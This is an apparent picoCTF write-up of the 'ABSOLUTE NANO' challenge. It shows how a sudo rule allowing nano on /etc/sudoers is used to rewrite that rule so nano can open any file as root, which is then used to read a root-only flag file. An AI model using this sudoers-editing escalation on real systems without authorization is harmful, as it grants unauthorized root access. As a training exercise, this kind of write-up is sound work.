# picoCTF - ABSOLUTE NANO

**Category**: General Skills
**Difficulty**: Medium

## Prompt

You have complete power with nano.

Think you can get the flag?

ssh -p &lt;port&gt; &lt;user&gt;@&lt;host&gt; using password &lt;password&gt;

## Solution

Once we've connected to the server, let's check the contents of our working
directory:

    $ ls -a
    .  ..  .bash_logout  .bashrc  .cache  .profile  flag.txt

We can see that this directory contains a `flag.txt` file. Let's try to view its
contents:

    $ cat flag.txt
    cat: flag.txt: Permission denied

We don't have permission to view it. Let's check its file permissions:

    $ ls -l flag.txt
    -r--r----- 1 root root 35 Feb  4 22:26 flag.txt

Based on these file permissions, only the file owner (`root`) can read this
file. Let's check our sudo configuration:

    $ sudo -l
    User ctf-player may run the following commands on challenge:
    (ALL) NOPASSWD: /bin/nano /etc/sudoers

This shows us that we can use `/bin/nano` as the root user on the `/etc/sudoers`
file without supplying a password. Let's make some edits to `/etc/sudoers` to
give ourselves some extra permissions using `sudo /bin/nano /etc/sudoers`.

Once we've opened the file for editing, lets navigate to the following line:

    ctf-player ALL=(ALL) NOPASSWD: /bin/nano /etc/sudoers

We can allow ourselves to use nano on *any* file by making the following
removing the `/etc/sudoers` portion of the line:

    ctf-player ALL=(ALL) NOPASSWD: /bin/nano

Once this is done, we can save the file and return to the shell. Now we can read
the contents of `flag.txt` to get the flag:

    sudo nano flag.txt

**SOLVED**

## Notes

NONE
